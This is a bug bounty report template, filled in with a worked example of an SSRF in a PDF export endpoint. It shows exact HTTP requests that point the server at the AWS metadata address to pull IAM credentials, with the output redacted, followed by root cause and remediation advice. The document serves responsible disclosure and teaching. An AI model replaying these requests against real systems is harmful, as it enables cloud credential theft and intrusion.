# Bug Report Template

> **Instructions:** Fill every section. Impact and PoC are what get you paid.
> Delete this instruction block before submitting.

---

## Title

**[SEVERITY] [VULN_TYPE] in [COMPONENT] allows [IMPACT]**

> Examples:
> - [Critical] SSRF via PDF export allows access to AWS metadata credentials
> - [High] IDOR in /api/invoices/{id} exposes financial records of all users
> - [Critical] Stored XSS in profile bio leads to account takeover

---

## Severity

| Field | Value |
|-------|-------|
| **Severity** | Critical / High / Medium / Low |
| **CVSS Score** | X.X (use https://cvss-calculator.com) |
| **CVSS Vector** | CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:N |
| **CWE** | CWE-XXX: Name |
| **Asset** | target.com / api.target.com |
| **Endpoint** | POST /api/v2/invoices/{id} |

---

## Vulnerability Description

[2–3 sentences explaining what the vulnerability is, technically. No fluff.]

The `/api/v2/export` endpoint passes a user-controlled `url` parameter directly to an internal HTTP client without validation. This allows an attacker to make the server issue arbitrary HTTP requests on their behalf, including requests to internal services and cloud metadata endpoints.

---

## Impact

> This is the most important section. Tie the vulnerability to real-world damage.
> Think: who is affected, what data/functionality is at risk, what can an attacker do?

An unauthenticated attacker can:
1. **Access AWS metadata credentials** at `http://169.254.169.254/latest/meta-data/iam/security-credentials/` and obtain temporary IAM credentials with [permissions].
2. **Enumerate internal services** on the `10.x.x.x` network range, including internal admin panels.
3. **Exfiltrate sensitive data** from internal APIs not exposed to the internet.

**Business impact:** Complete compromise of AWS environment, potential access to all customer data, full service disruption.

**Affected users:** All users / [X] users / Specific role

---

## Steps to Reproduce

> Be exact. A triage analyst must be able to reproduce this in under 5 minutes.
> Include: account type needed, all request details, expected vs actual result.

**Prerequisites:**
- A free/authenticated account on target.com
- Burp Suite or similar proxy

**Steps:**

1. Log in to `https://target.com` with any user account.

2. Navigate to **Dashboard → Export → PDF Export**.

3. Intercept the request with Burp Suite. The request will look like:
```http
POST /api/v2/export HTTP/1.1
Host: target.com
Content-Type: application/json
Authorization: Bearer eyJ...

{
  "type": "pdf",
  "url": "https://example.com/report"
}
```

4. Modify the `url` parameter to point to the AWS metadata endpoint:
```http
POST /api/v2/export HTTP/1.1
Host: target.com
Content-Type: application/json
Authorization: Bearer eyJ...

{
  "type": "pdf",
  "url": "http://169.254.169.254/latest/meta-data/iam/security-credentials/"
}
```

5. The server responds with the AWS credentials in the response body:
```json
{
  "status": "success",
  "content": "role-name\n"
}
```

6. Fetch the full credentials by requesting:
```
http://169.254.169.254/latest/meta-data/iam/security-credentials/role-name
```

---

## Proof of Concept

> Include screenshots, response snippets, and/or a minimal PoC script.
> Redact any real credentials or sensitive data you accessed.

### Request

```http
POST /api/v2/export HTTP/1.1
Host: target.com
Content-Type: application/json
Authorization: Bearer <token>

{"type":"pdf","url":"http://169.254.169.254/latest/meta-data/iam/security-credentials/"}
```

### Response

```http
HTTP/1.1 200 OK
Content-Type: application/json

{
  "status": "success",
  "content": "EC2-prod-role\n"
}
```

### Credentials Exfiltration

```http
POST /api/v2/export HTTP/1.1
Host: target.com
Content-Type: application/json
Authorization: Bearer <token>

{"type":"pdf","url":"http://169.254.169.254/latest/meta-data/iam/security-credentials/EC2-prod-role"}
```

```json
{
  "Code": "Success",
  "Type": "AWS-HMAC",
  "AccessKeyId": "ASIA**REDACTED**",
  "SecretAccessKey": "**REDACTED**",
  "Token": "**REDACTED**",
  "Expiration": "2024-01-01T12:00:00Z"
}
```

> I did NOT use these credentials. I immediately stopped after confirming the SSRF and capturing this response as proof.

### Screenshot

[Attach Burp Suite screenshot showing the full request/response]

---

## Root Cause

The `url` parameter in `ExportController.php` is passed directly to `Guzzle::get($url)` without any allowlist validation or SSRF mitigations (no SSRF library, no IP/hostname validation).

---

## Remediation

1. **Immediate:** Validate the `url` parameter against a strict allowlist of permitted domains.
2. **Short-term:** Implement a SSRF prevention library (e.g., `safecurl` for PHP). Block requests to RFC1918 addresses (10.x, 172.16-31.x, 192.168.x), loopback (127.x), link-local (169.254.x), and metadata endpoints.
3. **Long-term:** Route all outbound requests through an egress proxy that enforces these restrictions at the network level.

---

## References

- [OWASP SSRF Prevention Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Server_Side_Request_Forgery_Prevention_Cheat_Sheet.html)
- [HackerOne Report #341876 — SSRF in Shopify ($25,000)](https://hackerone.com/reports/341876)
- [PortSwigger SSRF Labs](https://portswigger.net/web-security/ssrf)

---

## Timeline

| Date | Event |
|------|-------|
| YYYY-MM-DD | Vulnerability discovered |
| YYYY-MM-DD | Report submitted |
| YYYY-MM-DD | Triaged / Needs more info / Accepted |
| YYYY-MM-DD | Fixed |

---

*Report submitted via HackerOne / Bugcrowd / Intigriti / Direct*
